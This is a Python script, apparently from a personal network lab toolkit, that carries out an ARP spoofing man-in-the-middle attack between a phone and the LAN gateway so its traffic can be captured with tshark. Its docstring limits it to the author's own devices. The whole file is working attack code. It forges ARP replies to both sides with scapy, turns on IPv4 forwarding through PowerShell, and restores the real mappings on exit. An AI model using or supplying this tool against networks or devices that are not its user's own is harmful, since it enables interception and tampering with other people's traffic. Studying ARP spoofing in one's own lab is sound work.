"""Optional ARP MITM for the lab LAN (own devices only).

Makes this PC the man-in-the-middle between the iPhone and the gateway so
tshark can see the phone's traffic. Enables IPv4 forwarding, poisons both
sides every interval, and restores the real mappings + forwarding state on
exit (Ctrl+C). Requires Npcap and an elevated shell.

    # look only (no packets sent, no forwarding change)
    python lab/tools/arp_mitm.py --target 192.168.8.181 --dry-run

    # run until Ctrl+C, capturing on the same interface in another shell:
    python lab/tools/arp_mitm.py --target 192.168.8.181
    tshark -i <iface> -f "host 192.168.8.181" -w lab/captures/mitm.pcapng

Without --target, the latest lab/snapshots/net-*.json candidate is used.
"""
from __future__ import annotations

import argparse
import json
import pathlib
import subprocess
import sys
import time

sys.path.insert(0, str(pathlib.Path(__file__).resolve().parent))
import _common as C  # noqa: E402


def ps(command: str) -> str:
    r = subprocess.run(
        ["powershell", "-NoProfile", "-Command", command],
        capture_output=True,
        text=True,
        timeout=30,
    )
    return (r.stdout or "").strip()


def iface_index(ip: str) -> str:
    return ps(f"(Get-NetIPAddress -IPAddress '{ip}' -ErrorAction Stop).InterfaceIndex")


def forwarding_state(index: str) -> str:
    return ps(f"(Get-NetIPInterface -InterfaceIndex {index} -AddressFamily IPv4).Forwarding")


def set_forwarding(index: str, state: str) -> bool:
    r = subprocess.run(
        [
            "powershell",
            "-NoProfile",
            "-Command",
            f"Set-NetIPInterface -InterfaceIndex {index} -AddressFamily IPv4 -Forwarding {state}",
        ],
        capture_output=True,
        text=True,
        timeout=30,
    )
    return r.returncode == 0


def latest_target() -> str | None:
    snaps = sorted(C.SNAPSHOTS.glob("net-*.json"))
    if not snaps:
        return None
    data = json.loads(snaps[-1].read_text(encoding="utf-8"))
    candidates = data.get("candidates") or []
    return candidates[0]["ip"] if candidates else None


def main() -> int:
    C.setup_console()
    ap = argparse.ArgumentParser(description="ARP MITM between phone and gateway")
    ap.add_argument("--target", default=None, help="phone IP (default: latest recon candidate)")
    ap.add_argument("--gateway", default=None, help="gateway IP (default: scapy route)")
    ap.add_argument("--interval", type=float, default=2.0)
    ap.add_argument("--duration", type=float, default=0.0, help="0 = until Ctrl+C")
    ap.add_argument("--dry-run", action="store_true")
    ap.add_argument("--no-forward", action="store_true", help="do not touch IPv4 forwarding")
    args = ap.parse_args()

    try:
        from scapy.all import ARP, Ether, conf, get_if_hwaddr, getmacbyip, sendp
    except Exception as exc:  # noqa: BLE001
        print(f"scapy required: {exc}")
        return 2

    target = args.target or latest_target()
    if not target:
        print("no target; pass --target or run net_recon.py first")
        return 1

    route = conf.route.route(target)
    iface = str(route[0])
    our_ip = route[1]
    gateway = args.gateway or route[2]
    if not gateway or gateway == "0.0.0.0":
        # On-link target: scapy reports no gateway for the subnet, so take the
        # default route's next hop instead.
        gateway = conf.route.route("8.8.8.8")[2]
    if not gateway or gateway == "0.0.0.0":
        print("no gateway; pass --gateway")
        return 1

    our_mac = get_if_hwaddr(iface)
    target_mac = getmacbyip(target)
    gateway_mac = getmacbyip(gateway)
    print(f"[*] iface={iface} our={our_ip} {our_mac}")
    print(f"[*] target={target} {target_mac}")
    print(f"[*] gateway={gateway} {gateway_mac}")
    if not target_mac or not gateway_mac:
        print("[!] could not resolve MACs; is the device on this L2 segment?")
        return 1

    index = iface_index(our_ip)
    original = forwarding_state(index) if index else ""
    print(f"[*] interface index={index or '?'} forwarding={original or '?'}")

    if args.dry_run:
        print("[dry-run] would poison both directions every", args.interval, "s")
        print("[dry-run] would enable forwarding:", original != "Enabled")
        return 0

    if not index:
        print("[!] cannot find interface index; run elevated or pass a static setup")
        return 1

    changed_forwarding = False
    if not args.no_forward and original != "Enabled":
        if set_forwarding(index, "Enabled"):
            changed_forwarding = True
            print("[*] IPv4 forwarding enabled")
        else:
            print("[!] could not enable forwarding (needs admin). Traffic will be dropped.")
            print("    re-run elevated, or enable manually: Set-NetIPInterface -InterfaceIndex",
                  index, "-Forwarding Enabled")
            return 1

    log = C.log_file("arp-mitm")
    handle = log.open("w", encoding="utf-8")

    def poison():
        sendp(Ether(dst=target_mac) / ARP(op=2, psrc=gateway, pdst=target, hwsrc=our_mac, hwdst=target_mac),
              iface=iface, verbose=False)
        sendp(Ether(dst=gateway_mac) / ARP(op=2, psrc=target, pdst=gateway, hwsrc=our_mac, hwdst=gateway_mac),
              iface=iface, verbose=False)

    def restore():
        for _ in range(5):
            sendp(Ether(dst=target_mac) / ARP(op=2, psrc=gateway, pdst=target, hwsrc=gateway_mac, hwdst=target_mac),
                  iface=iface, verbose=False)
            sendp(Ether(dst=gateway_mac) / ARP(op=2, psrc=target, pdst=gateway, hwsrc=target_mac, hwdst=gateway_mac),
                  iface=iface, verbose=False)
            time.sleep(0.2)

    print("[*] poisoning; press Ctrl+C to restore and exit")
    started = time.time()
    try:
        while True:
            poison()
            handle.write(f"{C.now_iso()} poisoned {target} <-> {gateway}\n")
            handle.flush()
            if args.duration and time.time() - started >= args.duration:
                break
            time.sleep(args.interval)
    except KeyboardInterrupt:
        print("\n[*] interrupted")
    finally:
        print("[*] restoring ARP mappings")
        restore()
        if changed_forwarding:
            set_forwarding(index, original or "Disabled")
            print(f"[*] forwarding restored to {original or 'Disabled'}")
        handle.close()
        print(f"[*] log={log}")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
